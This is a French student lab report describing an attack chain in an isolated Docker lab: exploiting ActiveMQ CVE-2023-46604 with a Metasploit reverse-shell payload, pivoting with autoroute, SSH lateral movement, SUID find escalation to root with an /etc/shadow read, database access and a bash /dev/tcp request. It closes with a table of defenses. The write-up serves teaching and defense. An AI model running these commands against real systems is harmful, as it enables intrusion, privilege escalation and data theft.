# TP6 — Exploitation, post-exploitation : entrer, pivoter, monter root

**Nom :** Paule
**Matricule :** HE134869
**Cours :** Sécurité informatique
**Labo :** environnement Docker isolé à 2 réseaux (DMZ + interne)

> ⚠️ **Cadre légal.** Toutes les techniques ci-dessous ont été réalisées **uniquement** sur les cibles isolées du labo (VM Kali + conteneurs Docker). Rejouer ces techniques sur un vrai site, réseau ou personne sans autorisation écrite est une **infraction pénale** en Belgique (art. 550bis, 314bis, 550ter) — même « juste pour voir », même si l'attaque échoue.

---

## Topologie du labo

| Réseau | Rôle | Hôtes |
|---|---|---|
| **DMZ** `172.23.0.0/24` | zone exposée | attaquant `172.23.0.2` · ActiveMQ `172.23.0.10` |
| **Interne** `172.24.0.0/24` | zone privée | `internal`/jump `172.24.0.3` (SSH) · web `172.24.0.4:80` · **base** `172.24.0.5:3306` · web2 `172.24.0.6:8080` |

L'hôte **ActiveMQ est *dual-homed*** (connecté aux deux réseaux) : c'est lui qui sert de **point de pivot** vers le réseau interne.

---

## Mission 0 — Reconnaissance

`nmap` sur la cible DMZ révèle un service **Apache ActiveMQ OpenWire 5.17.3** sur le port **61616**.

- Version vulnérable → **CVE-2023-46604** (désérialisation OpenWire → **RCE**).
- Gravité **CVSS 10.0**, présente au catalogue **CISA KEV** (exploitée par des rançongiciels).

**Capture — scan nmap** : `nmap -sV -p 61616 172.23.0.10` identifie `apachemq ActiveMQ OpenWire transport 5.17.3`.
![nmap : ActiveMQ OpenWire 5.17.3 sur 61616](captures/0-nmap-activemq.png)

---

## Mission 1 — Exploitation (ActiveMQ → root)

Exploitation via Metasploit :

```
use exploit/multi/misc/apache_activemq_rce_cve_2023_46604
set RHOSTS 172.23.0.10
set target 1
set payload cmd/linux/http/x64/meterpreter/reverse_tcp
set LHOST 172.23.0.2
set FETCH_SRVHOST 172.23.0.2
set SRVPORT 8082
set FETCH_SRVPORT 8083
exploit
```

➡️ Session **Meterpreter** ouverte : `getuid` = **root@activemq** (Debian 11.4).

> Le payload `fetch` fait télécharger le code par la cible depuis un petit serveur HTTP monté par Metasploit (`FETCH_SRVHOST`/`FETCH_SRVPORT`), puis ouvre un reverse shell Meterpreter (`LHOST`).

**Capture — module trouvé** : `search activemq` liste le module `exploit/multi/misc/apache_activemq_rce_cve_2023_46604` (rank excellent).
![search activemq : le module CVE-2023-46604](captures/1-search-module-cve.png)

**Capture — options de l'exploit** : RHOSTS `172.23.0.10:61616`, payload `cmd/linux/http/x64/meterpreter/reverse_tcp`.
![Options du module d'exploitation](captures/1-exploit-options.png)

**Capture — root sur ActiveMQ** : `getuid` → `Server username: root` ; `sysinfo` → `activemq`, Debian 11.4.
![getuid root@activemq + sysinfo](captures/1-getuid-root.png)

---

## Mission 2 — Pivot vers le réseau interne

Depuis la session Meterpreter (hôte dual-homed) :

```
run autoroute -s 172.24.0.0/24
background
```

Puis scan de ports du réseau interne à travers le pivot :

```
use auxiliary/scanner/portscan/tcp
set RHOSTS 172.24.0.4-6
set PORTS 22,80,3306,8080
run
```

➡️ Services découverts : `172.24.0.4:80`, `172.24.0.5:3306`, `172.24.0.6:8080`.

> `autoroute` ajoute une **route** dans Metasploit : tout trafic vers `172.24.0.0/24` passe automatiquement **par la session compromise**. Le réseau interne, injoignable depuis Kali, devient accessible.

**Capture — pas d'accès direct** : depuis le conteneur attaquant, `ping 172.24.0.5` échoue (100 % de perte) : l'interne n'est pas joignable sans pivot.
![Attaquant : ping direct de l'interne en échec](captures/2-attaquant-sans-acces-direct.png)

**Capture — scan via le pivot** : à travers la route, le portscan voit `172.24.0.4:80`, `172.24.0.5:3306`, `172.24.0.6:8080`.
![Portscan du réseau interne via le pivot](captures/2-pivot-portscan.png)

---

## Mission 3 — Mouvement latéral (SSH) + énumération SUID

Connexion SSH sur l'hôte interne à travers le pivot :

```
use auxiliary/scanner/ssh/ssh_login
set RHOSTS 172.24.0.3
set USERNAME jump
set PASSWORD jump3r!
run
```

➡️ Session shell **2** ouverte (`uid=1000(jump)`, hostname `internal`).

Recherche des binaires SUID :

```
sessions -i 2
id
find / -perm -4000 2>/dev/null
```

➡️ Binaire **anormal** repéré : **`/usr/bin/find`** (les autres — `su`, `passwd`, `mount`, `gpasswd`, `chsh`… — sont des SUID légitimes).

> Astuce rencontrée : le canal SSH pivoté de `ssh_login` peut échouer (`core_channel_open: Operation failed`). On fiabilise en montant d'abord un **proxy SOCKS** (`auxiliary/server/socks_proxy`) sur la route du pivot.

**Capture — session SSH ouverte** : `Success: 'jump:jump3r!'`, SSH **session 2** vers `172.24.0.3` (`uid=1000(jump)`, hostname `internal`).
![ssh_login via le pivot : session 2 sur l'interne](captures/3-ssh-login-success.png)

---

## Mission 4 — Élévation de privilèges (SUID find) + base de données

**Montée root via GTFOBins (`find`) :**

```
find . -exec /bin/sh -p \; -quit
id            # -> euid=0(root)
head -n 1 /etc/shadow
```

➡️ `euid=0(root)` confirmé, lecture de `/etc/shadow` réussie (preuve des droits root).

> `find` est SUID root : son option `-exec` lance `/bin/sh -p`, et le `-p` **conserve** les privilèges root → shell root.

**Capture — montée root** : `find . -exec /bin/sh -p \; -quit` → `euid=0(root)`, puis `head -n 1 /etc/shadow` lisible.
![SUID find : euid=0 root et lecture de /etc/shadow](captures/4-suid-find-root-shadow.png)

**Lecture de la base interne** (retour à `msf6` avec `Ctrl+Z` → `y`) :

```
use auxiliary/admin/mysql/mysql_sql
set RHOSTS 172.24.0.5
set USERNAME root
set PASSWORD int3rnal
set SQL select * from corpdb.secrets
run
```

➡️ 🚩 **`FLAG{deep_dive_db_access}`**

**Capture — flag base de données** : `select * from corpdb.secrets` renvoie `FLAG{deep_dive_db_access}`.
![MySQL corpdb.secrets : FLAG{deep_dive_db_access}](captures/4-db-flag.png)

---

## Mission 5 — Mouvement latéral final (`172.24.0.6:8080`)

Ni `curl` ni `wget` sur l'hôte interne → technique *living off the land* avec le socket réseau de **bash** :

```
sessions -i 2
bash -c 'exec 3<>/dev/tcp/172.24.0.6/8080; printf "GET / HTTP/1.0\r\n\r\n" >&3; cat <&3'
```

➡️ Réponse `HTTP/1.0 200 OK` → 🚩 **`FLAG{lateral_movement_success}`**

**Capture — flag mouvement latéral** : le socket `/dev/tcp` de bash renvoie `HTTP/1.0 200 OK` suivi de `FLAG{lateral_movement_success}`.
![bash /dev/tcp sur .6:8080 : FLAG{lateral_movement_success}](captures/5-lateral-flag.png)

> `/dev/tcp/HOST/PORT` est un pseudo-fichier **spécifique à bash** : il ouvre une connexion TCP sans aucun outil réseau installé. Il faut forcer `bash` car `/bin/sh` (dash) ne le gère pas.

---

## Mission 6 — Defenses & residual risk *(in English)*

| Attack step | Defense | Residual risk |
|---|---|---|
| **1. Initial access — ActiveMQ RCE (CVE-2023-46604)** | Patch ActiveMQ to a fixed version; keep the OpenWire port (61616) off untrusted networks; run the broker with least privilege (not as root) | A future 0-day could allow code execution before a patch exists |
| **2. Pivoting into the internal network** | Network segmentation: the DMZ host must not be dual-homed into the internal LAN; strict firewall rules between zones | A legitimate internal foothold can still reach allowed services → monitoring needed |
| **3. SSH lateral move + privilege escalation (SUID find)** | Strong, unique credentials + MFA for SSH; remove unnecessary SUID bits, audit SUID binaries, mount partitions `nosuid` | A misconfiguration or a SUID tool with a known bypass can reappear → continuous auditing |
| **4. Internal DB access + lateral to web service** | No default/weak DB credentials; least-privilege DB accounts; micro-segmentation so the DB only answers authorised hosts; application-layer auth | A compromised authorised host can still query the DB → defence-in-depth and logging |

**Key takeaway:** each step succeeded because **one layer of defense was missing**. The right posture is **defense in depth** — patching + segmentation + least privilege + monitoring — so that no single flaw allows an attacker to go from the internet edge all the way to the internal database.

---

## Ce que j'ai compris

Une attaque réelle n'est pas un seul « exploit » : c'est une **chaîne**. On entre par un service exposé non patché (ActiveMQ), on **pivote** parce que la machine compromise touche aussi le réseau interne, on rebondit en SSH avec un mot de passe faible, on **monte root** grâce à un binaire SUID mal configuré, puis on lit la base et on rebondit encore — le tout avec des outils déjà présents sur les machines. À chaque maillon, **une bonne pratique manquait** : patch, segmentation, mot de passe fort + MFA, moindre privilège. La leçon : la sécurité tient à la **défense en profondeur**, pas à une seule barrière.
